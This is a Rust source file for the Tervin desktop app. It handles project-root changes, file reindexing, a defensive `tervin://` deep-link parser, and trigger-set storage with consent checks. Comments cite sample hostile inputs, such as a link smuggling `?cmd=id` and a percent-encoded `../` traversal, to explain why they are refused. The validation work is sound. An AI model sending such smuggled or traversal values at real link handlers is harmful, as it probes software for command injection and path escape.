/// `Ok(None)` is the common answer and means the window did not move — most `cd`s stay
/// inside the project that is already open. `Ok(Some(path))` is the root now in force,
/// absolute, and the caller should show that rather than what it asked for.
#[tauri::command]
pub fn follow_project_root(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    window: tauri::Window,
    cwd: String,
) -> Result<Option<String>> {
    let before = state.project_root();
    let moved = follow_project(&state, &cwd);
    if let Some(now) = &moved {
        root_moved(&app, &window, &before, now);
    }
    Ok(moved)
}

/// The body of [`follow_project_root`], `pub` and reachable without a webview.
///
/// Extracted for the reason [`save_scrollback`] is: this decides where the next Thread
/// writes, which is a decision worth driving from a test, and one only a
/// `#[tauri::command]` could reach is one no test can drive.
pub fn follow_project(state: &Arc<AppState>, cwd: &str) -> Option<String> {
    let cwd = PathBuf::from(shellexpand_tilde(cwd));

    // Both halves of "a directory Tervin cut for a Thread": the registry, which is the
    // only widening of the project confinement, and the directory they are cut into —
    // named as well, because a checkout whose Thread has been forgotten is still on
    // disk and still not a project to point the window at.
    let mut worktrees = state.worktree_roots();
    worktrees.push(tervin_core::paths::worktrees_dir());

    let root = crate::state::project_root_for(&cwd, dirs::home_dir().as_deref(), &worktrees)?;
    // A root that has not changed is not a move. Returning it would be an index
    // rebuild and a triggers reload on every prompt, and a window announcing a
    // change nobody made.
    if root == *state.project_root.lock() {
        return None;
    }

    Some(open_project(state, &root))
}

/// Point the workspace at a project, and rebuild everything that described the last one.
///
/// The body of [`set_project_root`], extracted for the reason slice 18.0 extracted
/// [`resolve_request`]: a `#[tauri::command]` takes a `State`, a `State` exists only
/// inside a webview call, and a `tervin://project/…` link arrives at an AppKit event
/// with no webview anywhere near it. Writing the sequence out again there would be a
/// second answer to "what does opening a project mean" — one that could forget the
/// index, or the triggers, and drift from this one a release later.
///
/// `path` is a directory that has already been checked. Both callers do that first and
/// in different ways, because they are answering different questions: the command was
/// given a path by the person using Tervin, and the link was given one by whatever
/// produced the link — see [`navigation_for`].
pub fn open_project(state: &Arc<AppState>, path: &Path) -> String {
    let moved = *state.project_root.lock() != path;
    *state.project_root.lock() = path.to_path_buf();
    // A preview was let to a Thread for the work of the project that was open (spec 044 D9).
    if moved {
        state
            .previews
            .stop_all("Tervin, when another project was opened");
    }
    // A watch belongs to the project it was started for (#343).
    state.proofmesh_watch.keep_only(path);
    // And so do sidecars (spec 041).
    state.sidecars.keep_only(path);
    // Remembered so the next launch opens here rather than re-inferring.
    let _ = state
        .store
        .kv_set(crate::state::LAST_PROJECT_KEY, &path.display().to_string());

    // A new project means a new index. Off-thread, because every caller is answering
    // something a person is waiting on: a click in the palette, a link they opened, or
    // the prompt that reported a `cd`.
    reindex_project(state, path);

    // And a different `.tervin/triggers.toml`, or none. Kept on this thread because
    // leaving the previous project's triggers matching in the new one for even a moment
    // would be a trigger firing under an answer that was given about somewhere else.
    // Reading is all it does, and it enables nothing: whether a project trigger's
    // command may be dispatched is a separate question, asked when one fires.
    state.reload_project_triggers();

    path.display().to_string()
}

/// Walk `root` into the file index, on a walker thread there is only ever one of.
///
/// Returns as soon as the request is recorded; the walk itself is what takes the time.
///
/// One walker, and the newest root wins. A thread per call was right while the only
/// ways into [`open_project`] were the palette and a `tervin://` link — both of them a
/// deliberate press — and stopped being right when the project root started following
/// the focused pane, because `cd ~/big-monorepo` and then `cd ~/small-repo` a moment
/// later is two full-tree walks with nothing cancelling the first. Hopping between two
/// repositories stacked one per hop.
///
/// [`AppState::index_pending`] is both the queue and the flag: `Some` means a walker is
/// on it, so a request that finds one leaves its root behind and returns, and the
/// walker picks it up when the walk it is in finishes. Five hops therefore cost two
/// walks — the one already running, and one for wherever the window ended up.
///
/// Both sides do their check under the one lock, which is what makes the handover
/// airtight in either order: a request arriving as a walker retires either finds the
/// slot still full and is picked up, or finds it empty and starts a walker of its own.
///
/// The order the walks land in is still not this function's to guarantee — the startup
/// walk runs on a thread of its own and does not come through here — which is why
/// `FileIndex::rebuild` carries a ticket as well.
fn reindex_project(state: &Arc<AppState>, root: &Path) {
    crate::knowledge::spawn_index(state);
    {
        let mut pending = state.index_pending.lock();
        let walking = pending.is_some();
        *pending = Some(root.to_path_buf());
        if walking {
            return;
        }
    }

    let state = state.clone();
    std::thread::spawn(move || loop {
        let Some(root) = state.index_pending.lock().clone() else {
            return;
        };
        state.files.rebuild(&root);
        let mut pending = state.index_pending.lock();
        // Nothing newer arrived while that walk was running, so this walker is done and
        // the slot goes back to empty for the next project change to start one.
        if pending.as_deref() == Some(root.as_path()) {
            *pending = None;
            return;
        }
    });
}

// ============================================================ tervin:// links
//
// A `tervin://` link is untrusted input, and unusually so: macOS hands one to this
// process from whatever produced it — a page in a browser, a message, a document
// somebody opened — with no gesture behind it beyond a click on text that need not say
// where it goes. One sentence covers the whole surface: **a link may say what to look
// at, and may not say what to do.**
//
// That is true by construction rather than by review. `Navigation` has two variants,
// each naming something that is already on this machine: a directory, and a Thread
// already on record. There is no variant carrying a command, a prompt, a program, a
// setting, or bytes for a pane, so nothing downstream of the parser has anything to run
// even if the parser is wrong. What the parser adds is that everything which is not one
// of those two is refused *by name*, so a link that did something surprising can be
// found in the log rather than reasoned about afterwards.
//
// `tests/url_scheme.rs` holds both halves: a table of hostile links, each refused with
// the reason named, and a scan of this section and of the handler in `lib.rs` for any
// call that could execute anything.

/// The scheme Tervin answers to, without its colon.
///
/// Declared to macOS in `crates/tervin-app/Info.plist`, which the bundler merges into
/// the built app's own. `tests/url_scheme.rs` holds the two against each other: a scheme
/// this code accepts and the bundle does not claim would work only for whoever typed the
/// url into a terminal, and one the bundle claims and this code refuses would put Tervin
/// in the Open With list for links it does nothing about.
pub const URL_SCHEME: &str = "tervin";

/// The whole of what a link may ask for.
///
/// Two, and both of them nouns. The allowlist is the security argument — everything not
/// on it is refused before its path or its parameters are looked at — so it is written
/// out here rather than assembled from a match, and the test that a third entry is a
/// deliberate act reads this constant.
pub const VERBS: [&str; 2] = ["project", "thread"];

/// The longest link that will be looked at.
///
/// macOS bounds a path at `PATH_MAX` = 1024 bytes, and percent-encoding can take each
/// byte to three characters, so the longest legitimate `tervin://project/…` link is a
/// little over 3 KiB. 4 KiB is the next round number above that. The bound is here so
/// that a megabyte of url is refused before anything decodes it, compares it, or writes
/// a slice of it into a log line.
const MAX_URL_BYTES: usize = 4096;

/// The longest identifier a `tervin://thread/…` link may carry.
///
/// Tervin's own ids are 36 characters (`thr_` and a simple uuid), and
/// `ThreadId::from_external` also adopts ids a runtime issued, which are longer. 128 is
/// well past any of those and far short of a path, which is the other thing that could
/// be put there.
const MAX_THREAD_ID: usize = 128;

/// What a link asked Tervin to show.
///
/// Two variants, and the absence of a third is the feature. Each names something that
/// already exists: a directory on this disk, and a Thread already in the workspace
/// database. Neither carries anything that could be run, and adding a variant that did
/// would fail `tests/url_scheme.rs`, which matches on this exhaustively.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Navigation {
    /// Open a project. The path has been resolved and found inside the roots
    /// [`navigation_for`] allows.
    Project { path: PathBuf },
    /// Bring a Thread into view. The id belongs to a Thread the store holds.
    Thread { id: ThreadId },
}

/// Why a link was not acted on.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Refusal {
    /// A short, stable name for the rule that refused it. `'static` because every
    /// refusal in this file is one of a fixed set: a code assembled from the link would
    /// be the link naming its own refusal.
    pub code: &'static str,
    /// The sentence written to the log, which says what was asked for and what Tervin
    /// does instead. Nothing shows it to the user — see `crate::open_link` for why.
    pub reason: String,
}

impl Refusal {
    fn new(code: &'static str, reason: impl std::fmt::Display) -> Self {
        Self {
            code,
            reason: reason.to_string(),
        }
    }
}

/// A link that is *shaped* like one Tervin accepts, before anything on disk is asked.
///
/// Separate from [`Navigation`] because the two halves fail differently and a reader
/// needs to be able to tell them apart: this one is decided by the text alone, so
/// `tests/url_scheme.rs` can put a hundred hostile strings through it without a
/// database or a directory, while the half after it depends on what is on the machine.
///
/// Named for the target rather than the link because `tervin_core::Link` is already a
/// thing — a reference inside an agent event — and two types called `Link` a crate apart
/// would be two things a reader has to keep separate for no benefit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum LinkTarget {
    Project { path: PathBuf },
    Thread { id: String },
}

/// Which verb a link named.
///
/// An enum rather than the matched string, so that turning a verb into an action is a
/// match the compiler checks. The string form stays in [`VERBS`], which is what the
/// allowlist test reads.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Verb {
    Project,
    Thread,
}

impl Verb {
    fn named(text: &str) -> Option<Self> {
        // Case-insensitively, because the authority component of a url is
        // case-insensitive and macOS may hand this over already folded.
        if text.eq_ignore_ascii_case(VERBS[0]) {
            Some(Verb::Project)
        } else if text.eq_ignore_ascii_case(VERBS[1]) {
            Some(Verb::Thread)
        } else {
            None
        }
    }

    fn as_str(self) -> &'static str {
        match self {
            Verb::Project => VERBS[0],
            Verb::Thread => VERBS[1],
        }
    }
}

/// A piece of a link, made fit to appear in a sentence.
///
/// Both halves are about where that sentence ends up. [`first_line`] bounds it to eighty
/// characters of a single line, because a refusal is a sentence and not a copy of what
/// was sent; and every remaining control character becomes `?`, because these sentences
/// are written to a log a person reads in a terminal, where an escape sequence would
/// move the cursor rather than be read.
fn quoted(text: &str) -> String {
    let line: String = first_line(text)
        .chars()
        .map(|c| if c.is_control() { '?' } else { c })
        .collect();
    format!("`{line}`")
}

/// Split on the first `needle`, returning what came before and what came after it.
///
/// `None` for the second half means the character was not there at all, which is a
/// different fact from it being there with nothing after it: `?` with an empty query is
/// still a link carrying parameters, and is refused as one.
fn split_marker(text: &str, needle: char) -> (&str, Option<&str>) {
    match text.split_once(needle) {
        Some((before, after)) => (before, Some(after)),
        None => (text, None),
    }
}

/// Decide what a link *says*, using nothing but the link.
///
/// The order of the checks is deliberate. The verb is decided before the query and the
/// fragment, so the log names what was asked for rather than how it was spelled; and
/// everything is decided before the filesystem or the database is touched, so a link
/// that will be refused is refused without Tervin looking anything up on its behalf.
pub fn link_for(url: &str) -> std::result::Result<LinkTarget, Refusal> {
    if url.len() > MAX_URL_BYTES {
        return Err(Refusal::new(
            "too_long",
            format!(
                "A link of {} bytes was refused unread. Nothing Tervin accepts is longer \
                 than {MAX_URL_BYTES}.",
                url.len()
            ),
        ));
    }

    let Some((scheme, rest)) = url.split_once(':') else {
        return Err(Refusal::new(
            "not_a_url",
            format!(
                "{} names no scheme, so it is not a link at all.",
                quoted(url)
            ),
        ));
    };
    if !scheme.eq_ignore_ascii_case(URL_SCHEME) {
        return Err(Refusal::new(
            "not_our_scheme",
            format!(
                "{} is not a {URL_SCHEME}:// link. Tervin was handed it by mistake and \
                 does nothing with it.",
                quoted(scheme)
            ),
        ));
    }
    let Some(rest) = rest.strip_prefix("//") else {
        return Err(Refusal::new(
            "no_verb",
            format!(
                "{} names no verb. A link is {URL_SCHEME}://project/<path> or \
                 {URL_SCHEME}://thread/<id>, and nothing else.",
                quoted(url)
            ),
        ));
    };

    let (before_fragment, fragment) = split_marker(rest, '#');
    let (authority, query) = split_marker(before_fragment, '?');
    let (verb, tail) = split_marker(authority, '/');

    let Some(verb) = Verb::named(verb) else {
        return Err(Refusal::new(
            "unknown_verb",
            format!(
                "{} is not something a link may ask for. A {URL_SCHEME}:// link may name \
                 a project or a thread; anything else is a request to *do* something, \
                 which a link does not get to make.",
                quoted(verb)
            ),
        ));
    };
    let verb_name = verb.as_str();

    // A query and a fragment are refused rather than ignored, and on the accepted verbs
    // as much as on anything else. Parameters are the shape a link takes when it wants
    // to carry an instruction, so `tervin://project/x?cmd=id` is refused here rather
    // than opening `x` and quietly dropping the rest — which would leave the allowlist
    // as the only thing standing between a page and a parameter somebody later reads.
    if let Some(query) = query {
        return Err(Refusal::new(
            "carries_a_query",
            format!(
                "A {URL_SCHEME}://{verb_name} link carried the query {}. No verb takes \
                 parameters.",
                quoted(query)
            ),
        ));
    }
    if let Some(fragment) = fragment {
        return Err(Refusal::new(
            "carries_a_fragment",
            format!(
                "A {URL_SCHEME}://{verb_name} link carried the fragment {}. No verb takes \
                 one.",
                quoted(fragment)
            ),
        ));
    }

    let Some(tail) = tail else {
        return Err(Refusal::new(
            "nothing_named",
            format!(
                "A {URL_SCHEME}://{verb_name} link named nothing to open. What to open is \
                 the rest of the link."
            ),
        ));
    };
    let decoded = percent_decoded(tail)?;

    // Before either verb looks at what it was given. `..` cannot be part of a real
    // directory name or a real id, so there is no legitimate link this costs; and the
    // refusal is worth having even though canonicalising would catch a traversal
    // anyway, because it names what happened. It runs on the decoded text specifically:
    // `%2e%2e%2f` is the same request as `../` and has to be the same refusal.
    if let Some(refusal) = traversal_in(&decoded) {
        return Err(refusal);
    }

    match verb {
        Verb::Project => {
            if decoded.is_empty() {
                return Err(Refusal::new(
                    "nothing_named",
                    format!(
                        "A {URL_SCHEME}://project link named no directory. The path is the \
                         rest of the link: {URL_SCHEME}://project/Users/you/code/thing."
                    ),
                ));
            }
            // The separator the authority was split on is the path's leading slash, so
            // what a project link can name is an absolute path and only that. A relative
            // one is not a case to catch here: there is no way to write it.
            Ok(LinkTarget::Project {
                path: PathBuf::from(format!("/{decoded}")),
            })
        }
        Verb::Thread => {
            // One trailing slash is how a browser and the Finder both spell "no more
            // path", so it is trimmed rather than refused; anything else with a
            // separator in it is more than one identifier.
            let id = decoded.strip_suffix('/').unwrap_or(&decoded);
            if id.is_empty() {
                return Err(Refusal::new(
                    "nothing_named",
                    format!("A {URL_SCHEME}://thread link named no Thread."),
                ));
            }
            if id.contains('/') {
                return Err(Refusal::new(
                    "not_one_identifier",
                    format!(
                        "{} is more than one segment. A {URL_SCHEME}://thread link names \
                         exactly one Thread.",
                        quoted(id)
                    ),
                ));
            }
            if id.len() > MAX_THREAD_ID {
                return Err(Refusal::new(
                    "not_one_identifier",
                    format!(
                        "A Thread id of {} characters was refused. No id Tervin issues or \
                         adopts is longer than {MAX_THREAD_ID}.",
                        id.len()
                    ),
                ));
            }
            Ok(LinkTarget::Thread { id: id.to_string() })
        }
    }
}

/// The refusal for a `..` in `path`, if there is one.
fn traversal_in(path: &str) -> Option<Refusal> {
    path.split('/').any(|segment| segment == "..").then(|| {
        Refusal::new(
            "traversal",
            format!(
                "{} climbs out of what it names. A link says which thing to open, not how \
                 to get there from somewhere else.",
                quoted(path)
            ),
        )
    })
}

/// Undo the percent-encoding a url arrives in, refusing anything that is not text.
///
/// Hand-written rather than reached for, because the decisions are the point: an
/// incomplete escape is a refusal rather than a literal `%`, bytes that are not UTF-8
/// are a refusal rather than a lossy replacement, and a control character is a refusal
/// wherever it appears. That last one covers the NUL that would truncate a path on its
/// way into a system call, and the escape sequence that would otherwise be written to a
/// log a person is reading.
fn percent_decoded(text: &str) -> std::result::Result<String, Refusal> {
    let bytes = text.as_bytes();
    let mut out: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut at = 0;
    while at < bytes.len() {
        if bytes[at] != b'%' {
            out.push(bytes[at]);
            at += 1;
            continue;
        }
        // `get` rather than a slice: the two characters after a `%` may be the middle of
        // a multi-byte character, in which case this is not an escape and asking for it
        // as a string returns nothing rather than panicking.
        let escape = text
            .get(at + 1..at + 3)
            .filter(|pair| pair.bytes().all(|b| b.is_ascii_hexdigit()))
            .and_then(|pair| u8::from_str_radix(pair, 16).ok());
        let Some(byte) = escape else {
            return Err(Refusal::new(
                "malformed_escape",
                format!(
                    "{} is not a percent-escape. A link that Tervin cannot read exactly is \
                     refused rather than guessed at.",
                    quoted(&text[at..])
                ),
            ));
        };
        out.push(byte);
        at += 3;
    }

    let decoded = String::from_utf8(out).map_err(|_| {
        Refusal::new(
            "not_text",
            "A link decoded to bytes that are not text. Nothing Tervin opens is named in \
             anything but UTF-8.",
        )
    })?;
    if let Some(control) = decoded.chars().find(|c| c.is_control()) {
        return Err(Refusal::new(
            "control_character",
            format!(
                "A link carried U+{:04X}, a control character. A path with a NUL in it is \
                 not the path it looks like, and an escape sequence in one is not text at \
                 all.",
                control as u32
            ),
        ));
    }
    Ok(decoded)
}

/// Decide what a link names on *this* machine, or refuse it.
///
/// The second half of the parse, and the one that needs the workspace: a project has to
/// be a directory that is there, and a Thread has to be one the store holds. Both are
/// refusals rather than questions, which is the difference between this and
/// [`open_path`]. That command asks the user about a path outside the project, because a
/// path printed by a command they ran is theirs and clicking it is a decision they took.
/// A link is not: it arrives from whatever produced it, the click that opened it was on
/// text that need not have said where it went, and there is nobody to ask — so a link
/// that names somewhere outside the open project and the home directory is refused, with
/// no confirmation route to be talked through.
///
/// It reads a directory entry and one row of the workspace database, so it belongs off
/// the main thread; `crate::open_link` is what puts it there.
pub fn navigation_for(
    state: &Arc<AppState>,
    url: &str,
) -> std::result::Result<Navigation, Refusal> {
    match link_for(url)? {
        LinkTarget::Project { path } => {
            let named = path.display().to_string();
            // Canonicalised before the comparison, so a symlink inside the home
            // directory pointing at a volume outside it is one case with the rest rather
            // than the one that gets through. Same rule as `decide_and_open` and as ACP
            // filesystem access; three answers to one question would eventually be three
            // different answers.
            let resolved = path.canonicalize().map_err(|e| {
                Refusal::new(
                    "no_such_path",
                    format!("{} cannot be opened: {e}.", quoted(&named)),
                )
            })?;
            if !resolved.is_dir() {
                return Err(Refusal::new(
                    "not_a_dir",
                    format!(
                        "{} is not a directory, and a project is one.",
                        quoted(&named)
                    ),
                ));
            }
            if !contained_by(
                &resolved,
                &state.project_root(),
                dirs::home_dir().as_deref(),
            ) {
                return Err(Refusal::new(
                    "outside_the_roots",
                    format!(
                        "{} is outside the open project and your home directory. Open it \
                         from the palette, where the choice is yours.",
                        quoted(&resolved.display().to_string())
                    ),
                ));
            }
            // Contained, and still no project: rooted at the home directory, every file
            // the user owns is in a Thread's reach. `carries_no_intent` refuses it on
            // every other route to a project root, and a link is the route with nobody
            // behind the choice.
            if dirs::home_dir().is_some_and(|home| is_or_contains(&resolved, &home)) {
                return Err(Refusal::new(
                    "home_directory",
                    format!(
                        "{} is your home directory, or above it, and a link does not \
                         make that a project. Open it from the palette, where the choice \
                         is yours.",
                        quoted(&resolved.display().to_string())
                    ),
                ));
            }
            Ok(Navigation::Project { path: resolved })
        }
        LinkTarget::Thread { id } => {
            let id = ThreadId::from_external(id);
            // A Thread already on record, which is the whole grant: a link can point at
            // a conversation that happened, and cannot bring one into being.
            match state.store.get_thread(&id) {
                Ok(Some(_)) => Ok(Navigation::Thread { id }),
                Ok(None) => Err(Refusal::new(
                    "no_such_thread",
                    format!(
                        "{} is not a Thread this workspace holds.",
                        quoted(id.as_str())
                    ),
                )),
                Err(e) => Err(Refusal::new(
                    "unreadable",
                    format!(
                        "{} could not be looked up: {e}. A link is refused when Tervin \
                         cannot tell whether what it names exists.",
                        quoted(id.as_str())
                    ),
                )),
            }
        }
    }
}

/// Whether `dir` is `inner` or a directory above it, asked of the filesystem.
///
/// Device and inode rather than spelling, because two names can be one directory: a
/// volume that folds case answers to `/Users/ALICE` and `/Users/alice` alike, and
/// whether `canonicalize` returns the stored spelling is the platform's choice. macOS
/// does on APFS, measured on 2026-11-14; a case-folding directory on Linux does not.
/// Off unix there is no inode to ask for and the comparison is the textual one.
/// A mount that shows the same directory under a different device and inode, a bindfs
/// mirror of home for one, is two directories to this question and is not recognised.
fn is_or_contains(dir: &Path, inner: &Path) -> bool {
    let inner = inner.canonicalize().unwrap_or_else(|_| inner.to_path_buf());
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        let Ok(dir) = std::fs::metadata(dir) else {
            return inner.starts_with(dir);
        };
        inner
            .ancestors()
            .filter_map(|above| std::fs::metadata(above).ok())
            .any(|above| above.dev() == dir.dev() && above.ino() == dir.ino())
    }
    #[cfg(not(unix))]
    {
        inner.starts_with(dir)
    }
}

/// The event carrying a link's destination to the window.
///
/// Emitted by `crate::open_link` after the host has done its half. Named here beside the
/// other event constants rather than in `lib.rs`, so the one place a reader looks for
/// "what does this process emit" has all of them.
pub const LINK_OPENED_EVENT: &str = "link://opened";

// ============================================================ triggers
//
// Storage and a surface. What a saved set does is match: every open pane's
// `BlockBuilder` scans against it, and a match arrives at the UI as `trigger://fired`
// — which the notice rail shows.
//
// A trigger that names `capture` also leaves a note on the Block the match happened in,
// which is what `crate::trigger_capture` does and where the mark on the matched line
// comes from. It needs a Block: a pane that never opens one — `ssh build-server`, or a
// pane with no shell integration — is matched and notified and has nothing to annotate,
// because an annotation is a range of a Block's stored output and there is no such
// output there.
//
// A trigger that names `run` has its command carried out on `trigger://fired`, and
// nothing in this process runs it: `ui/src/lib/triggers.ts` puts the command to Tervin
// Rules through `rules_evaluate` and submits it at the pane's prompt only if a rule or
// a person allows it. That is where the gate is because that is where the bytes are
// written — a second submitter here would make `steprunner.ts`'s header false, and its
// header is the argument for there being exactly one.
//
// A trigger that names `start_thread` is carried the same way and for the same reason:
// the prompt and its `attach_output` opt-in travel on `trigger://fired`, and nothing in
// this process starts a Thread or reads a Block's output for one. `ui/src/lib/triggers.ts`
// waits for the Block the match happened in to finish — the output does not exist until
// then — reads it back through `block_output`, and starts the Thread with it attached.
// Without the opt-in it starts nothing and says so: attaching output is the whole of
// what that action is, and a trigger that did not ask for it did not ask for a smaller
// version of it. `triggers_save` says only how many triggers are in force, never that
// any of them did anything.
//
// ## Two sets, one of which the user did not write
//
// A project's `.tervin/triggers.toml` is compiled alongside the user's own — one
// `RegexSet` pass answers for both — and marked `TriggerSource::Project` all the way
// through. Highlight, notify and capture happen for a committed trigger exactly as they
// do for a typed one, because none of them runs anything or sends anything.
//
// `run` and `start_thread` do not. They wait for the answer the `.tervin/` panel asks
// for, read by `AppState::project_consent` at the moment a match is handled rather than
// when the file was loaded — so a `git pull` that rewrites the file makes the answer
// stale and turns them off without a restart. A held-back match still travels: the
// event carries `withheld`, naming the reason and how many actions it covers, and never
// the command line itself. Nothing here is a claim that a project trigger *ran*
// anything; it is a claim that one matched.

/// How many triggers may be stored, enabled or not.
///
/// Separate from `block_engine::trigger::MAX_TRIGGERS`, which is how many *enabled*
/// ones compile at once and is the number the throughput in `PERFORMANCE.md` was
/// measured against. A library of triggers that are mostly switched off costs nothing
/// to match, so storing four times the compiled cap leaves room for one — and past
/// that a request is no longer a person editing a settings panel.
pub const MAX_STORED_TRIGGERS: usize = 4 * block_engine::trigger::MAX_TRIGGERS;

/// Longest sample [`triggers_test`] scans, in bytes.
///
/// The command runs on the caller's thread rather than the blocking pool, because it
/// opens nothing and starts nothing: it compiles one pattern and runs the same scanner
/// a pane runs. This is what keeps that true. At the slowest throughput
/// `benches/trigger_scan.rs` measured — 140 MiB/s, colour-heavy output where every
/// line matches — 256 KiB is under 2 ms, well inside a frame; a pasted sample larger
/// than that is a log file rather than the output someone copied out of a pane.
const MAX_SAMPLE_BYTES: usize = 256 * 1024;

/// The name a pattern under test is reported by.
///
/// [`block_engine::TriggerProblem::sentence`] opens with the trigger's name, and a
/// pattern being tried out in a field does not have one yet — so it borrows a phrase
/// that reads as one sentence: "This trigger did not compile and matches nothing: …".
const PATTERN_UNDER_TEST: &str = "This trigger";

/// The trigger set as stored, and how much of it is running.
///
/// Both, because they are different numbers and the difference is the honest part: a
/// panel that listed six triggers while four were compiled would be describing a
/// capability Tervin does not have.
#[derive(Debug, Serialize)]
pub struct TriggerSet {
    /// Every trigger as stored, in the user's own order — including any that did not
    /// compile. A save that dropped those would delete the text of the trigger the
    /// user is in the middle of fixing.
    pub triggers: Vec<block_engine::Trigger>,
    /// The open project's own triggers, from `.tervin/triggers.toml`, as read.
    ///
    /// Beside the user's rather than mixed into them, and not editable here: they belong
    /// to a file in a repository, and Tervin does not write `.tervin/` — a committed
    /// file edited behind its author's back is a reviewable artefact with two authors.
    /// Empty for the vast majority of projects.
    pub project: Vec<block_engine::Trigger>,
    /// What stands for the open project's `.tervin/`, which is what decides whether the
    /// `run` and `start_thread` actions above are dispatched. Read fresh when one of
    /// them fires, so this is what stood a moment ago rather than a promise.
    pub project_consent: crate::state::Consent,
    /// The enabled triggers that are not running, each with the sentence saying why.
    /// Both sets: a project pattern that will not compile is reported here too, and the
    /// `.tervin/` panel shows the same list.
    pub problems: Vec<TriggerProblemView>,
    /// How many are compiled and would be matched against output — the user's own and
    /// the project's together, because they are one set and one `RegexSet` pass.
    pub in_force: usize,
    /// How many enabled triggers compile at once, so the panel can say so before the
    /// user writes the fifty-first rather than after.
    pub max_enabled: usize,
    /// How many may be stored in total.
    pub max_stored: usize,
    /// Set when the stored value could not be read at all, carrying the reason. An
    /// empty list means "you have no triggers"; this is what keeps it from also
    /// meaning "your triggers could not be read".
    pub unreadable: Option<String>,
    /// Which stored value `triggers` was read from, handed back by a save so it replaces only
    /// that one (#494).
    pub revision: String,
}

/// One trigger that is not running, named and explained.
///
/// The sentence rather than the [`block_engine::TriggerTrouble`] it came from: every
/// arm of that enum already has one written for a person, and a second wording
/// assembled in TypeScript would be the same fact said twice and drifting.
#[derive(Debug, Serialize)]
pub struct TriggerProblemView {
    pub id: String,
    pub name: String,
    pub sentence: String,
}

impl From<&block_engine::TriggerProblem> for TriggerProblemView {
    fn from(problem: &block_engine::TriggerProblem) -> Self {
        Self {
            id: problem.id.clone(),
            name: problem.name.clone(),
            sentence: problem.sentence(),
        }
    }
}

/// Describe the running set beside the stored one.
///
/// The two are compiled from the same value — `AppState::new` compiles what it read,
/// and [`triggers_save`] compiles what it wrote — so they agree by construction. The
/// one way they can part is a database edited underneath a running Tervin, and the
/// honest answer there is the set that is actually matching output, which is this one.
fn trigger_set(
    stored: Vec<block_engine::Trigger>,
    unreadable: Option<String>,
    revision: String,
    active: &crate::state::ActiveTriggers,
    project: Vec<block_engine::Trigger>,
    project_consent: crate::state::Consent,
) -> TriggerSet {
    TriggerSet {
        triggers: stored,
        project,
        project_consent,
        problems: active
            .problems
            .iter()
            .map(TriggerProblemView::from)
            .collect(),
        in_force: active.compiled.len(),
        max_enabled: block_engine::trigger::MAX_TRIGGERS,
        max_stored: MAX_STORED_TRIGGERS,
        unreadable,
        revision,
    }
}

/// The user's own triggers, and which of them are running.
#[tauri::command]
pub async fn triggers_list(state: State<'_, Arc<AppState>>) -> Result<TriggerSet> {
    let reading = Arc::clone(&state);
    // A database read, and for the answer a walk of `.tervin/`, so off the UI thread.
    let (stored, unreadable, revision, consent) = blocking(move || {
        let (stored, unreadable, revision) = crate::state::read_triggers_at(&reading.store)?;
        Ok((stored, unreadable, revision, reading.project_consent()))
    })
    .await?;
    let project = state.project_triggers();
    Ok(trigger_set(
        stored,
        unreadable,
        revision,
        &state.triggers(),
        project.as_ref().clone(),
        consent,
    ))
}

/// Why a whole trigger set is refused, or `None` if it can be stored.
///
/// These are the faults that cannot be reported per trigger, because the report *is*
/// per trigger and is made by id and by name: a duplicate id makes two rows into one
/// row, and a nameless trigger has nothing for a sentence to name it by. Everything
/// else — a pattern that does not compile, a pattern too long, a set past the compiled
/// cap — is a problem on one trigger and leaves the others running.
///
/// Public because it is the whole of what [`triggers_save`] refuses, and a refusal that
/// is only reachable through a `State` is a refusal no test can put a case to.
pub fn trigger_set_refusal(triggers: &[block_engine::Trigger]) -> Option<CommandError> {
    if triggers.len() > MAX_STORED_TRIGGERS {
        return Some(CommandError::new(
            "too_many_triggers",
            format!(
                "Tervin stores up to {MAX_STORED_TRIGGERS} triggers and this set has {}. \
                 Nothing was saved.",
                triggers.len()
            ),
        ));
    }
    if let Some(unnamed) = triggers.iter().position(|t| t.name.trim().is_empty()) {
        return Some(CommandError::new(
            "unnamed_trigger",
            format!(
                "Trigger {} has no name, and a trigger is reported by its name wherever it \
                 fires. Nothing was saved.",
                unnamed + 1
            ),
        ));
    }
    let mut seen = std::collections::HashSet::new();
    if let Some(duplicate) = triggers.iter().find(|t| !seen.insert(t.id.as_str())) {
        return Some(CommandError::new(
            "duplicate_trigger",
            format!(
                "Two triggers share the id `{}`, so editing one would edit both. Nothing \
                 was saved.",
                duplicate.id
            ),
        ));
    }
    // The ids a project's own triggers are given by their place in its file. One set
    // answers for both, so a trigger stored under one of those would be told apart from
    // the project's by nothing that goes by id (#472).
    if let Some(taken) = triggers.iter().find(|t| {
        t.id.starts_with(block_engine::workspace_dir::PROJECT_TRIGGER_ID_PREFIX)
    }) {
        return Some(CommandError::new(
            "project_trigger_id",
            format!(
                "`{}` has the id of one of the project's own triggers, which Tervin reads \
                 from its .tervin/. Nothing was saved.",
                taken.name
            ),
        ));
    }
    // Provenance, and it is the one refusal here with a consequence beyond the panel.
    // `TriggerSource` is what says whether a trigger was written on this machine or
    // arrived with a `git clone`, and that is the question consent to a `.tervin/` is
    // asked about. Storing a trigger labelled `project` in the user's own set would
    // launder the answer — so it is refused rather than relabelled, because rewriting a
    // field to make a save succeed is how a provenance mark stops meaning anything.
    if let Some(borrowed) = triggers
        .iter()
        .find(|t| t.source != block_engine::TriggerSource::Global)
    {
        return Some(CommandError::new(
            "not_a_global_trigger",
            format!(
                "`{}` is marked as coming from the project's .tervin/, which is a set \
                 Tervin reads from the project rather than one it stores here. Nothing \
                 was saved.",
                borrowed.name
            ),
        ));
    }
    None
}

/// What [`triggers_save`] answers when the list it was handed was edited from a stored set
/// another window or process has since saved over. The window lays its edits over theirs.
const TRIGGERS_CHANGED: &str = "triggers_changed";
const TRIGGERS_CHANGED_SENTENCE: &str =
    "Your triggers were saved from another window since this list was read, so nothing was saved.";

/// Replace the trigger set: store it, compile it, and put the result in force.
///
/// A pattern that does not compile does **not** refuse the save. It is stored with the
/// rest, reported by name, and matches nothing — because a broken pattern is what a
/// pattern looks like halfway through being typed, and refusing the save would either
/// throw the user's text away or leave them unable to save the four triggers that are
/// fine because the fifth is not. The triggers that did compile, including the ones
/// that were already running, go on running.
///
/// The store write and the swap are [`AppState::save_triggers`], in that order, so a
/// write that failed leaves the previously compiled set in force.
